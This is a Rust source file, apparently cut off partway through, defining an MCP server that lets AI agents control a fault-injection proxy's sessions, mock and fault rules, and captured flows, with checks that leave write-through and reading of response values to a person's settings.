//! The MCP server (docs/spec/03-mcp.md): tools for AI agents, backed by the control API of a running daemon.
//! Every tool returns structured content; mutating tools return what undoes them (the rule id).

use rmcp::handler::server::wrapper::Parameters;
use rmcp::model::{CallToolRequestParams, CallToolResponse, CallToolResult, ContentBlock, Implementation, ServerCapabilities, ServerConfig};
use rmcp::{ErrorData as McpError, ServerHandler, tool, tool_handler, tool_router};
use schemars::JsonSchema;
use serde::Deserialize;
use serde_json::{Map, Value, json};

use crate::client::Client;
use std::sync::{Arc, Mutex};

#[derive(Clone)]
pub struct FaultProxyMcp {
    client: Client,
    /// Where the secret is: read for each call, as zesty may be started for the first time after this server.
    folder: Option<std::path::PathBuf>,
    /// The session every tool acts on (this connection's agent): `session_use` changes it.
    session: Arc<Mutex<String>>,
    /// The one that this very call acts on, from its start to its end: another call may change the above meanwhile.
    at: String,
    /// What this agent made itself, and may take away again without a question: that leaves everything as it was before.
    mine: Arc<Mutex<Mine>>,
    /// The zesty that runs is from before 0.7 and doesn't know what agents made: it is asked to add, and to take away only what this agent knows
    /// by its number.
    old: bool,
}

#[derive(Default)]
struct Mine {
    /// By session and id, the number of the arming.
    rules: std::collections::HashMap<(String, String), u64>,
    /// By name, the number that zesty gave it: one of that name made since is another's.
    sessions: std::collections::HashMap<String, String>,
    /// By session, the number of the bad line that it switched on last.
    lines: std::collections::HashMap<String, u64>,
}

/// Stage a new evidence file (an existing one is refused): see `client::Staged`.
fn stage_new(path: &str) -> Result<crate::client::Staged, McpError> {
    crate::client::Staged::stage(std::path::Path::new(path), false).map_err(|e| McpError::invalid_params(format!("{path}: {e}"), None))
}

#[derive(Deserialize, JsonSchema)]
pub struct FlowId {
    /// A flow id from flows_list.
    pub flow: u64,
}

#[derive(Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
#[schemars(inline)]
pub enum Line {
    Slow,
    Lift,
    Off,
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct Network {
    /// To change it. Left out: how it is now.
    pub line: Option<Line>,
    /// For `slow`: 1 to 600, 60 without it.
    pub for_secs: Option<u64>,
}

#[derive(Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ShowPerson {
    /// One request, by its flow id.
    pub flow: Option<u64>,
    /// Or a search: words in the path, method, status or outcome.
    pub search: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
pub struct FlowGet {
    /// A flow id from flows_list.
    pub flow: u64,
    /// Also its kept answer (JSON up to 256 KB, sensitive keys masked), or only its fields where agents may not read values. The session must
    /// keep answers: capture_set.
    pub include_body: Option<bool>,
}

#[derive(Deserialize, JsonSchema)]
pub struct ChangeAnswer {
    /// The flow whose answer to change.
    pub flow: u64,
    /// The whole answer, edited: a copy of flow_get's `answer.body`. Masked values left alone stay real.
    pub body: Option<Value>,
    /// Another status, 200 to 599.
    pub status: Option<u16>,
    /// A name of your own for it: then no other change for the same request takes its place.
    pub id: Option<String>,
    /// false: arm nothing, return a rule to keep.
    pub arm: Option<bool>,
}

#[derive(Deserialize, JsonSchema)]
pub struct CaptureSet {
    /// false also drops the answers kept so far, once nobody else wants them kept.
    pub on: bool,
    /// With `on: false`: the `turn` that turning it on gave (from session_create: `capture_turn`). Only that one is given back,
    /// and answers are still kept for anyone else who asked. Without it, they stop for all.
    pub turn: Option<u64>,
}

#[derive(Deserialize, JsonSchema)]
pub struct RunsQuery {
    /// Newest first; default 20.
    pub limit: Option<usize>,
}

#[derive(Deserialize, JsonSchema)]
pub struct RunGet {
    /// A run id.
    pub id: String,
    /// How many of its flows to include, the newest ones (default 0).
    pub flows: Option<usize>,
}

#[derive(Deserialize, JsonSchema)]
pub struct SessionEnd {
    /// Session name: letters, digits, - and _.
    pub name: String,
    /// The run it saves, as session_create returned it: needed for a session made with `save_run`, wrong for any other.
    pub run_id: Option<String>,
    /// Save the session's flows to this new local HAR file, from the same step that ends it (an existing file is refused).
    pub har_path: Option<String>,
    /// Make that HAR share-safe: id-like path segments as {id}, no bodies.
    pub har_share: Option<bool>,
}

#[derive(Deserialize, JsonSchema)]
pub struct HarExport {
    /// A new local file to write the HAR to, e.g. /tmp/run.har (an existing file is refused, never overwritten).
    pub path: String,
    /// Share-safe HAR: id-like path segments as {id}, no bodies.
    pub share: Option<bool>,
}

#[derive(Deserialize, JsonSchema)]
pub struct SessionName {
    /// Session name: letters, digits, - and _.
    pub name: String,
}

#[derive(Deserialize, JsonSchema)]
pub struct NewSession {
    /// Session name: letters, digits, - and _.
    pub name: String,
    /// Claim this WireGuard peer's traffic (`zesty-fault-proxy wg peer list`).
    pub wireguard_peer: Option<String>,
    /// Claim traffic from this source IP (an emulator or a second machine).
    pub source: Option<String>,
    /// Give it a proxy port of its own (0 = any free port) for devices that share an address: emulators on one
    /// machine, cloud-farm tunnels. Point the device's proxy at the returned port.
    pub port: Option<u16>,
    /// Rules document (YAML or JSON) to start with.
    pub document: Option<String>,
    /// Switch this connection to the new session (default true).
    pub r#use: Option<bool>,
    /// End it after this many idle seconds (no traffic, no API calls); 0 = never. Default: 1800 with only a port, which
    /// closes, else never. A device or browser still connected then carries on without this session's rules and write block: its writes
    /// reach the real API.
    pub ttl_secs: Option<u64>,
    /// Keep the JSON answers of forwarded requests, masked, from the start (later: capture_set).
    pub capture_bodies: Option<bool>,
    /// Stop the app caching target responses (no 304s, nothing kept), so every request reaches the rules.
    pub no_cache: Option<bool>,
    /// Save a private record of the run on this machine when session_end ends it with the `run_id` this returns. It holds rule
    /// ids, check names, match patterns and the label as written: no secrets in them.
    pub save_run: Option<bool>,
    /// The saved run's label: only with `save_run`.
    pub label: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
pub struct Document {
    /// A rules document, YAML or JSON. Its format: `rules_lint` with an empty one.
    pub document: String,
}

#[derive(Deserialize, JsonSchema)]
pub struct ArmRule {
    /// One rule: `{"id"?, "match": {...}, "respond"|"forward"|"fail"|"throttle"|"block"|"pass": ..., "limits"?: {...}}`.
    pub rule: Value,
    /// Default: ahead of everything, but behind a `fail` if it lets the request go on. `first`: ahead of that too. `last`: a fallback.
    pub position: Option<Position>,
}

#[derive(Deserialize, JsonSchema)]
#[serde(rename_all = "lowercase")]
#[schemars(inline)]
pub enum Position {
    First,
    Last,
}

#[derive(Deserialize, JsonSchema)]
pub struct Undo {
    /// A rule's id, as arming it returned.
    pub id: Option<String>,
    /// The number that came with the id: only that arming then, never one that somebody has put in its place since.
    pub arm: Option<u64>,
    /// Instead: the name of a check (`expect_add`). All of that name go.
    pub check: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
pub struct UndoAll {
    /// Take back all checks too.
    pub checks: Option<bool>,
}

#[derive(Deserialize, JsonSchema)]
pub struct FlowsQuery {
    /// Also connections that passed by unread, such as the phone's own.
    pub all: Option<bool>,
    /// Newest first; default 20, max 1000.
    pub limit: Option<u32>,
    pub host: Option<String>,
    /// e.g. served, forwarded, blocked, failed:reset, tunnelled.
    pub outcome: Option<String>,
    /// A path pattern, as in rules: `{name}` for one segment, `**` for the rest.
    pub path: Option<String>,
    pub method: Option<String>,
    pub status: Option<u16>,
    pub rule: Option<String>,
    /// Only flows after this flow id: pass the newest id you have seen to get what is new.
    pub since: Option<u64>,
}

#[derive(Deserialize, JsonSchema)]
pub struct RulesExplain {
    /// A flow already seen, judged by the rules armed now. Give this, or `document`, `method` and `url`.
    pub flow: Option<u64>,
    /// A rules document (YAML or JSON text), as a file would hold it.
    pub document: Option<String>,
    /// e.g. GET.
    pub method: Option<String>,
    /// e.g. https://api.example.com/v2/bills/42?page=2
    pub url: Option<String>,
    /// Request headers as `Name: value`.
    pub headers: Option<Vec<String>>,
    /// A JSON request body, as text.
    pub body: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
pub struct WaitForFlow {
    /// Only that they arrived: takes `count` and `timeout_ms` only. A match as in rules: `{"path": "/v1/bills", "headers"?: {...}}`.
    #[serde(rename = "match")]
    pub matcher: Option<Value>,
    /// The rule that should have handled it (its id).
    pub rule: Option<String>,
    pub host: Option<String>,
    pub status: Option<u16>,
    /// e.g. `served`, `forwarded`, `failed:reset`, `throttled`.
    pub outcome: Option<String>,
    /// Rules path syntax: `{name}` one segment, `**` the rest.
    pub path: Option<String>,
    pub method: Option<String>,
    /// Only flows after this flow id.
    pub since: Option<u64>,
    /// Only requests that started after this `flow_mark`, so that one already under way doesn't count.
    pub after: Option<u64>,
    /// How many to wait for (default 1).
    pub count: Option<u64>,
    /// Give up after this long (default 10000, max 120000).
    pub timeout_ms: Option<u64>,
}

#[derive(Deserialize, JsonSchema)]
pub struct Expectations {
    /// A list of `{"name", "match", "count", "body_keys"?, "within_ms"?}`.
    pub expectations: Value,
}

/// All a rules document can hold, for an agent that has no other page to read. A test parses it.
pub const FORMAT: &str = r#"version: 1
targets: [api.example.com]            # hosts to read: names only
allow_writes: [{ method: POST, path: /v1/drafts }]   # writes that may reach the API, only if the person wants that; method WEBSOCKET: all that the app sends there
rules:                                # the first match wins; one action each
  - id: bills-down
    match: { host: api.example.com, method: GET, path: "/v1/accounts/{id}/bills" }   # {id}: one segment; /** at the end: the rest. Or path_regex
    respond: { status: 503, body: { error: down } }   # or body_text; headers, delay_ms; or sequence: [{ status: 503 }, { status: 200 }]
    limits: { times: 1 }              # or after, probability, window_ms
  - match: { path: /v1/pay, query: { q: a }, headers: { x-key: { regex: ".+" } }, body: [{ pointer: /amount, equals: 5 }] }   # body: or exists, fields
    fail: { kind: reset }             # close, malformed; hang with for_ms, truncate with after_bytes, slow_body with bytes_per_sec; for a WebSocket cut with after_ms or code
  - match: { path: /v1/user }
    forward: { delay_ms: 500, rewrite: { status: 200, merge: { name: Ann }, set: [{ pointer: /tags, value: [] }] } }   # or to: "http://localhost:3000"
  - match: { path: "/v1/**" }
    throttle: { latency_ms: 300, down_kbps: 256 }   # or block: { status: 403 }, or pass: true
expect:                               # checks, as for expect_add; `verify` looks at them
  - { name: paid once, match: { method: POST, path: /v1/pay }, count: 1 }   # or count: { min: 1, max: 3 }; within_ms, body_keys
"#;

/// The settings in `health` that only a person changes (agents.rs).
const WRITES: &str = "agents_allow_writes";
const ANSWERS: &str = "agents_read_answers";
const SWITCH_WRITES: &str = "\"Agents may let writes through\" in zesty Studio, under Running";
const SLOW: &str = "agents_slow_phones"; // `status` says it; whether one goes on zesty decides
const SWITCH_SLOW: &str = "\"Agents may make a phone's line bad\" in zesty Studio, under Running";
/// How long a phone stays slow for an agent that doesn't say. One that breaks off leaves none behind for ten minutes.
const AGENT_SECS: u64 = 60;
const TELL: &str = "Tell them what it is and why you need it; don't run or switch anything for them.";
const NO_VALUES: &str = "agents may not read the values in the app's answers here, as they would leave this computer. That is for the person to decide, who has two ways: to look for themselves, in zesty Studio (`show` brings it up beside you) or with `zesty-fault-proxy fixture from-flow FLOW --out FILE`; or to turn on \"Agents may read whole answers\" in zesty Studio, under Running. Don't run or switch anything for them.";

/// Take out of `v` each line that lets a blocked write through, as a field and in the words of a reason. Whether there was one.
fn without_leave(v: &mut Value) -> bool {
    match v {
        Value::Array(all) => all.iter_mut().fold(false, |had, v| without_leave(v) | had),
        Value::Object(row) => {
            let line = row.get("to_allow").and_then(Value::as_str).filter(|line| line.starts_with("allow_writes: ")).map(str::to_string);
            if let Some(line) = &line {
                row.shift_remove("to_allow");
                if let Some(Value::String(reason)) = row.get_mut("reason") {
                    *reason = reason.replace(&format!("{}{line}", crate::carry::TO_ALLOW), "").trim_end().into();
                }
            }
            row.values_mut().fold(line.is_some(), |had, v| without_leave(v) | had)
        }
        _ => false,
    }
}

/// Whether the zesty that runs knows nothing of what agents made. One that can't be read is neither.
async fn older(client: &Client) -> Result<bool, McpError> {
    let health = client.ok("GET", "/v1/health", None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
    if !health["version"].is_string() {
        return Err(unclear("which zesty runs"));
    }
    Ok(!health["features"].as_array().is_some_and(|f| f.iter().any(|f| f == "agents_own")))
}

/// What an older daemon can't refuse beforehand isn't done.
fn restart() -> CallToolResult {
    CallToolResult::structured_error(json!({"detail": "nothing was done: the zesty that runs is older than these tools, and can't tell beforehand whose that is, or whether a write would get out by it. It has to be started again: ended where it was started (Control and C in its window, or `zesty-fault-proxy stop` if `zesty-fault-proxy start` had started it), then `zesty-fault-proxy start`. That ends everybody's sessions, so it is for the person: tell them, and don't do it for them"}))
}

/// What an answer is made of, without a value from it. A name may be one, `{"by_account": {"12-3456": {}}}`: those are counted, with what the first
/// of a length holds.
fn shape(body: &Value) -> Value {
    match body {
        Value::Object(o) => {
            let (named, hidden): (Vec<_>, Vec<_>) = o.iter().partition(|(k, _)| crate::har::share_path(k) == **k);
            let mut out: Map<String, Value> = named.into_iter().map(|(k, v)| (k.clone(), shape(v))).collect();
            let mut lengths = std::collections::BTreeMap::new();
            hidden.into_iter().for_each(|(k, v)| lengths.entry(k.chars().count()).or_insert((0, v)).0 += 1);
            out.extend(lengths.into_iter().map(|(length, (n, first))| (if n == 1 { format!("a name of {length} characters") } else { format!("{n} names of {length} characters") }, shape(first))));
            out.into()
        }
        Value::Array(a) => json!({"list_of": a.len(), "first": a.first().map(shape)}),
        Value::String(s) => json!(format!("text, {} characters", s.chars().count())),
        Value::Number(_) => json!("number"),
        Value::Bool(_) => json!("true or false"),
        Value::Null => json!("null"),
    }
}

/// What an armed rule is, without the values it may carry: the match's host, method and path (header and query
/// names only, body pointers only), the action's kind and status, and its limits. No header values, no bodies.
fn rule_summary(rule: &Value) -> Value {
    let m = &rule["match"];
    let names = |v: &Value| v.as_object().map(|o| o.keys().cloned().collect::<Vec<_>>());
    let action = ["respond", "forward", "fail", "throttle", "block", "pass"].into_iter().find(|k| rule.get(*k).is_some());
    let set = |v: Value| -> Value {
        match v {
            Value::Object(o) => Value::Object(o.into_iter().filter(|(_, x)| !x.is_null()).collect()),
            other => other,
        }
    };
    let summary = json!({
        "match": {
            "host": m["host"], "method": m["method"], "path": m["path"], "path_regex": m["path_regex"],
            "headers": names(&m["headers"]), "query": names(&m["query"]),
            "body": m["body"].as_array().map(|b| b.iter().map(|c| c["pointer"].clone()).collect::<Vec<_>>()),
        },
        "action": action,
        "status": action.and_then(|a| rule[a].get("status")).cloned(),
        "kind": rule["fail"].get("kind").cloned(),
        "to": rule["forward"].get("to").cloned(),
        "limits": rule.get("limits").cloned(),
    });
    // Only what is set, so it reads like the rule did.
    let mut summary = set(summary);
    if let Some(m) = summary.get_mut("match") {
        *m = set(m.take());
    }
    summary
}

/// Where a shortcut applies. `path` supports `{id}` (one segment) and a trailing `**`.
#[derive(Deserialize, JsonSchema)]
pub struct Target {
    pub path: String,
    pub method: Option<String>,
    pub host: Option<String>,
    /// Stop after this many hits (e.g. 1 to fail once, then recover).
    pub times: Option<u64>,
}

#[derive(Deserialize, JsonSchema)]
pub struct FaultFlaky {
    #[serde(flatten)]
    pub target: Target,
    /// Chance each matching request fails, (0, 1].
    pub probability: f64,
    /// Fail with this status (default 503), or …
    pub status: Option<u16>,
    /// … with this connection fault (reset, close, hang, malformed). Not both.
    pub kind: Option<String>,
}

#[derive(Deserialize, JsonSchema)]
pub struct MockResponse {
    #[serde(flatten)]
    pub target: Target,
    pub status: Option<u16>,
    pub body: Option<Value>,
    /// Successive answers, instead of `status` and `body`; the last repeats. Each: `{"status", "body"?}`.
    pub sequence: Option<Value>,
}

#[derive(Deserialize, JsonSchema)]
pub struct RewriteResponse {
    #[serde(flatten)]
    pub target: Target,
    /// JSON merge patch applied to the real response body.
    pub merge: Option<Value>,
    /// `[{"pointer": "/data/items", "value": []}]`
    pub set: Option<Value>,
    /// Replace the status too.
    pub status: Option<u16>,
}

fn base_rule(t: &Target) -> Map<String, Value> {
    let mut m = Map::new();
    m.insert("path".into(), json!(t.path));
    if let Some(v) = &t.method {
        m.insert("method".into(), json!(v));
    }
    if let Some(h) = &t.host {
        m.insert("host".into(), json!(h));
    }
    let mut rule = Map::new();
    rule.insert("match".into(), Value::Object(m));
    if let Some(times) = t.times {
        rule.insert("limits".into(), json!({"times": times}));
    }
    rule
}

/// Takes out what says nothing to an agent: the schema's own version, number formats and their limits, and "or null" where an argument may
/// be left out anyway. What is accepted stays the same: this server reads the arguments itself.
fn lean(schema: &mut Value) {
    match schema {
        Value::Array(all) => all.iter_mut().for_each(lean),
        Value::Object(o) => {
            o.retain(|k, v| !matches!(k.as_str(), "$schema" | "format") && !(matches!(k.as_str(), "minimum" | "maximum") && (*v == 0 || *v == u16::MAX)) && !(k == "default" && *v == false));
            if let Some(Value::Array(types)) = o.get_mut("type") {
                types.retain(|t| t != "null");
                if let [one] = &types[..] {
                    o["type"] = one.clone();
                }
            }
            o.values_mut().for_each(lean);
        }
        _ => {}
    }
}

#[tool_router]
impl FaultProxyMcp {
    pub fn new(client: Client, session: &str) -> Self {
        Self { client, folder: None, session: Arc::new(Mutex::new(session.to_string())), at: session.to_string(), mine: Default::default(), old: false }
    }

    /// For an agent's program, which starts it once: also while zesty isn't running.
    pub fn of_folder(folder: std::path::PathBuf, session: &str) -> anyhow::Result<Self> {
        let client = Client::from_env(&folder).or_else(|_| anyhow::Ok(Client::of_folder(crate::client::control_address()?, &folder)))?;
        Ok(Self { folder: Some(folder), ..Self::new(client, session) })
    }

    /// The tools with their schemas as short as they can be: every word of them is read by every agent.
    fn router() -> rmcp::handler::server::router::tool::ToolRouter<Self> {
        let mut router = Self::tool_router();
        for route in router.map.values_mut() {
            let mut schema = Value::Object((*route.attr.input_schema).clone());
            lean(&mut schema);
            if let Value::Object(schema) = schema {
                route.attr.input_schema = Arc::new(schema);
            }
        }
        router
    }

    /// Every tool, as an agent sees it.
    pub fn tools() -> Vec<rmcp::model::Tool> {
        Self::router().list_all()
    }

    /// `/v1/sessions/<current>`.
    fn s(&self) -> String {
        format!("/v1/sessions/{}", self.current())
    }

    fn current(&self) -> String {
        self.at.clone()
    }

    /// Session names go into URLs: refuse what the daemon wouldn't accept before building one.
    fn named(name: &str) -> Result<&str, McpError> {
        crate::sessions::check_name(name).map(|()| name).map_err(|e| McpError::invalid_params(e, None))
    }

    async fn api(&self, method: &str, path: &str, body: Option<String>) -> Result<CallToolResult, McpError> {
        match self.client.read(method, path, body.as_deref()).await {
            Ok((status, value)) if (200..300).contains(&status) => Ok(CallToolResult::structured(value)),
            Ok((status, mut value)) => {
                // It ended meanwhile, perhaps by somebody else's hand.
                let current = self.current();
                let more = value["detail"].as_str().and_then(|d| d.strip_prefix(&format!("no session {current}"))).filter(|more| more.is_empty() || more.starts_with(". "));
                if let Some(more) = more.filter(|_| status == 404) {
                    value["detail"] = json!(format!("the session {current} has ended: choose another with session_use (session_list names them){more}"));
                }
                Ok(CallToolResult::structured_error(value))
            }
            Err(e) => Err(McpError::internal_error(format!("{e:#}"), None)),
        }
    }

    /// Whether a person lets agents do this. Asked each time. None: a daemon from before 0.6, which knows neither the setting nor how to keep to it.
    async fn said(&self, what: &str) -> Result<Option<bool>, McpError> {
        let health = self.client.ok("GET", "/v1/health", None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        Ok(health[what].as_bool())
    }

    async fn may(&self, what: &str) -> Result<bool, McpError> {
        Ok(self.said(what).await? == Some(true))
    }

    /// Refuses what would give an agent the values of the app's answers, unless a person lets it. `instead`: what goes without them.
    async fn no_values(&self, instead: &str) -> Result<Option<CallToolResult>, McpError> {
        Ok((!self.may(ANSWERS).await?).then(|| CallToolResult::structured_error(json!({"detail": format!("not done: {NO_VALUES} {instead}")}))))
    }

    /// `if_safe` for what may let a write out: unless a person lets agents do that. No word of the agent's own changes it, as nobody could know
    /// whether it asked. `older`: what a daemon from before 0.6 gets.
    async fn if_safe(&self, older: bool) -> Result<Option<String>, McpError> {
        Ok(self.said(WRITES).await?.map_or(older, |on| !on).then(|| "1".to_string()))
    }

    /// Whether a daemon from before 0.6 runs, in whose session a write could get out: it can't refuse that beforehand, so it isn't asked to. That is
    /// so after each update, until somebody restarts it.
    async fn older_lets_go(&self) -> Result<bool, McpError> {
        let health = self.client.ok("GET", "/v1/health", None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        if health[WRITES].is_boolean() {
            return Ok(false);
        }
        // It says so since 0.5, for all of its rules.
        let says = health["features"].as_array().is_some_and(|all| all.iter().any(|f| f == "disarm_if_safe"));
        let session = self.client.ok("GET", &self.s(), None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        Ok(!says || session["if_all_undone"].is_string())
    }

    /// The writes that session `name` lets through. None: not known.
    async fn lets_through(&self, name: &str) -> Option<Vec<Value>> {
        let list = self.client.ok("GET", "/v1/sessions", None).await.ok()?;
        list["sessions"].as_array()?.iter().find(|s| s["name"] == name)?["allow_writes"].as_array().cloned()
    }

    /// After an undo or an end that the daemon refused, because a write could get out: what, and the two ways that a person has. `command` is theirs.
    /// After one that it did: what is let through now.
    async fn guarded(&self, mut result: CallToolResult, done: &str, session: &str, command: &str) -> CallToolResult {
        let Some(v) = &mut result.structured_content else { return result };
        let refused = v["status"] == 409 && [crate::engine::UNDONE, crate::sessions::ENDED].iter().any(|why| v["detail"] == *why);
        if !refused && v["note"].is_null() {
            return result;
        }
        let through = self.lets_through(session).await;
        if !refused {
            match through {
                Some(through) if !through.is_empty() => v["lets_through"] = json!(through),
                Some(_) => {}
                None => v["not_known"] = json!({"lets_through": "which writes this session lets through couldn't be asked: see session_list"}),
            }
            return result;
        }
        let what = through.iter().flatten().filter_map(Value::as_str).collect::<Vec<_>>().join("; ");
        let what = if done == "ended" || what.is_empty() { "an app's next write to a host that this session reads".into() } else { what };
        v["detail"] = json!(format!("nothing was {done}: {what} could reach the real API then. That is for the person to decide, who has two ways: to run `{command}` themselves, or to turn on {SWITCH_WRITES}. {TELL}"));
        result
    }

    fn mine(&self) -> std::sync::MutexGuard<'_, Mine> {
        self.mine.lock().unwrap_or_else(std::sync::PoisonError::into_inner)
    }

    /// A rule that a call has just armed in this session.
    fn armed(&self, id: &Value, arm: &Value) {
        if let (Some(id), Some(arm)) = (id.as_str(), arm.as_u64()) {
            self.mine().rules.insert((self.current(), id.into()), arm);
        }
    }

    /// A reply whose `list` is cut down by `keep`, with the number left out as `count`.
    async fn cut(&self, path: &str, list: &str, keep: impl FnOnce(&mut Vec<Value>), count: &str) -> Result<CallToolResult, McpError> {
        let mut result = self.api("GET", path, None).await?;
        if let Some(v) = &mut result.structured_content
            && let Some(items) = v.get_mut(list).and_then(Value::as_array_mut)
        {
            let all = items.len();
            keep(items);
            v[count] = json!(all - items.len());
            return Ok(CallToolResult::structured(v.take()));
        }
        Ok(result)
    }

    async fn arm(&self, rule: Map<String, Value>, position: Option<Position>) -> Result<CallToolResult, McpError> {
        let rule = Value::Object(rule);
        let position = position.map(|p| if matches!(p, Position::First) { "first" } else { "last" }.to_string());
        // Not ahead of a rule that holds a write back, where a person has let writes through: that would let this one go.
        let may = self.said(WRITES).await?;
        let behind = (may == Some(false)).then(|| "1".to_string());
        let goes_on = crate::rules::parse_rule(rule.clone()).map_or(true, |r| crate::engine::lets_go_on(&r.action));
        // An older one doesn't know that: behind all, then.
        let position = if may.is_none() && goes_on { Some("last".to_string()) } else { position };
        let q = crate::client::query(&[("position", position), ("behind_answers", behind)]);
        match self.client.read("POST", &format!("{}/rules?{q}", self.s()), Some(&rule.to_string())).await {
            Ok((status, value)) if (200..300).contains(&status) => {
                has_id(&value)?;
                self.armed(&value["id"], &value["arm"]);
                let mut out = json!({"id": value["id"], "arm": value["arm"], "session": self.current(), "armed": rule_summary(&rule)});
                if value["warnings"].as_array().is_some_and(|w| !w.is_empty()) {
                    out["warnings"] = value["warnings"].clone();
                }
                // It may stand in front of one that held a write back.
                if may == Some(true) && goes_on {
                    match self.lets_through(&self.current()).await {
                        Some(through) if !through.is_empty() => out["lets_through"] = json!(through),
                        Some(_) => {}
                        None => out["not_known"] = json!({"lets_through": "which writes this session lets through couldn't be asked: see session_list"}),
                    }
                }
                Ok(CallToolResult::structured(out))
            }
            // The daemon's reason only: the rule as sent may hold a cookie in a match or data in a body.
            Ok((_, value)) => Ok(CallToolResult::structured_error(value)),
            Err(e) => Err(McpError::internal_error(format!("{e:#}"), None)),
        }
    }

    #[tool(description = "The sessions, one per device or test, and which one you are on. `hosts`: what each reads: faults can be served there, and writes are blocked but for `allow_writes`. Any other host passes unread, its writes too.", annotations(read_only_hint = true, open_world_hint = false))]
    async fn session_list(&self) -> Result<CallToolResult, McpError> {
        let list = self.client.ok("GET", "/v1/sessions", None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        let all = known(&list, "sessions", "which sessions there are")?;
        let current = self.current();
        if all.iter().any(|s| s["name"] == current) {
            return Ok(CallToolResult::structured(json!({"current": current, "sessions": list["sessions"]})));
        }
        let gone = self.api("GET", &self.s(), None).await?.structured_content.unwrap_or_default();
        Ok(CallToolResult::structured(json!({"current": null, "note": gone["detail"], "sessions": list["sessions"]})))
    }

    #[tool(description = "Start a session that claims one device's traffic (a WireGuard peer, a source IP or a port of its own), and switch to it unless `use` is false.", annotations(open_world_hint = false))]
    async fn session_create(&self, Parameters(p): Parameters<NewSession>) -> Result<CallToolResult, McpError> {
        Self::named(&p.name)?;
        let health = self.client.ok("GET", "/v1/health", None).await.map_err(|e| McpError::internal_error(format!("{e:#}"), None))?;
        // An older daemon would make the session and save nothing.
        if p.save_run == Some(true) && !health["features"].as_array().is_some_and(|f| f.iter().any(|x| x == "saved_runs_v1")) {
            return Ok(CallToolResult::structured_error(json!({"detail": "this daemon doesn't save runs (it is older than this client); no session was made"})));
        }
        let doc = p.document.as_deref().map(crate::rules::parse).transpose();
        // One that this server can't read isn't passed on: a newer daemon might read it, and what it lets through with it.
        if let Err(e) = &doc
            && health[WRITES] != true
        {
            return Ok(CallToolResult::structured_error(json!({"status": 422, "detail": e.to_string()})));
        }
        if let Ok(Some(doc)) = &doc
            && !doc.allow_writes.is_empty()
            && health[WRITES] != true
        {
            let writes: Vec<String> = doc.allow_writes.iter().map(crate::engine::allowance).collect();
            let flags: String = [("peer", p.wireguard_peer.as_deref().map(crate::flows::for_shell)), ("source", p.source.as_deref().map(crate::flows::for_shell)), ("port", p.port.map(|p| p.to_string()))].into_iter().filter_map(|(k, v)| Some(format!(" --{k} {}", v?))).collect();
            return Ok(CallToolResult::structured_error(json!({"detail": format!(
                "no session was made: it would let {} through to the real API. That is for the person to decide, who has two ways: to start this session themselves, with the document in a file, by \
                 `zesty-fault-proxy session new {}{flags} --rules FILE` (you go on with session_use then), or to turn on {SWITCH_WRITES}. {TELL} \
                 To see what the app does when a write fails or its answer is lost, none of it is needed: `fail` ends it before the API.",
                writes.join("; "), p.name
            )})));
        }
        let body = json!({"name": p.name, "save_run": p.save_run.unwrap_or_default(), "label": p.label, "client": {"wireguard_peer": p.wireguard_peer, "source": p.source, "port": p.port}, "document": p.document, "ttl_secs": p.ttl_secs, "capture_bodies": p.capture_bodies, "no_cache": p.no_cache});
        let name = p.name.clone();
        let doc = doc.unwrap_or_default();
        let through: Vec<String> = doc.iter().flat_map(|d| &d.allow_writes).map(crate::engine::allowance).collect();
        let nothing_read = p.document.is_none() || doc.as_ref().is_some_and(|d| d.targets.is_empty() && d.rules.iter().all(|r| r.matcher.host.is_none()));
        let mut result = self.api("POST", "/v1/sessions", Some(body.to_string())).await?;
        if result.is_error != Some(true) && !result.structured_content.as_ref().is_some_and(|v| v["name"].is_string()) {
            return Err(unclear("whether the session was made"));
        }
        if result.is_error != Some(true) && p.r#use != Some(false)
            && let Ok(mut s) = self.session.lock()
        {
            *s = p.name;
        }
        if result.is_error != Some(true)
            && let (Some(v), Some(other)) = (&mut result.structured_content, other_version(&health))
        {
            warn(v, other);
        }
        if result.is_error != Some(true) {
            if let Some(number) = result.structured_content.as_mut().and_then(Value::as_object_mut).and_then(|v| v.shift_remove("instance")).as_ref().and_then(Value::as_str) {
                self.mine().sessions.insert(name, number.into());
            }
            if !through.is_empty() && let Some(v) = &mut result.structured_content {
                v["lets_through"] = json!(through);
            }
            if nothing_read && let Some(v) = &mut result.structured_content {
                warn(v, "this session reads no host: what the app sends goes past it unread, and its writes are real. Name the API's in the document's `targets`".into());
            }
        }
        Ok(result)
    }

    #[tool(description = "Make every other tool act on this session. The reply names its hosts (`targets`), rules and checks.", annotations(idempotent_hint = true, open_world_hint = false))]
    async fn session_use(&self, Parameters(p): Parameters<SessionName>) -> Result<CallToolResult, McpError> {
        let result = self.api("GET", &format!("/v1/sessions/{}", Self::named(&p.name)?), None).await?;
        if result.is_error != Some(true)
            && let Ok(mut s) = self.session.lock()
        {
            *s = p.name.clone();
        }
        Ok(result)
    }

    #[tool(description = "End a session that an agent made: returns its final summary and expectation results, and frees its device for `default`. A `note`: a real write can follow. This connection falls back to `default` if it was using it.", annotations(destructive_hint = true, open_world_hint = false))]
    async fn session_end(&self, Parameters(p): Parameters<SessionEnd>) -> Result<CallToolResult, McpError> {
        let name = Self::named(&p.name)?;
        if p.har_share == Some(true) && p.har_path.is_none() {
            return Err(McpError::invalid_params("har_share needs har_path (the share-safe HAR is written there)".to_string(), None));
        }
        if p.har_path.is_some() && p.har_share != Some(true) && let Some(no) = self.no_values("With `har_share: true` the HAR is written without bodies.").await? {
            return Ok(no);
        }
        // Nor does an older one say whose session it is, or what gets out by its end.
        if self.said(WRITES).await?.is_none() {
            return Ok(restart());
        }
        // Its own, by the number: no question. If that one is gone, nothing is ended, and the next call is about another's.
        let made = self.mine().sessions.remove(name);
        if self.old && made.is_none() {
            return Ok(restart());
        }
        let safe = if made.is_some() { None } else { self.if_safe(false).await? };
        // Staged before ending, so a bad path fails while the session still exists; dropped (removed) on any failure.
        let staged = p.har_path.as_deref().map(stage_new).transpose()?;
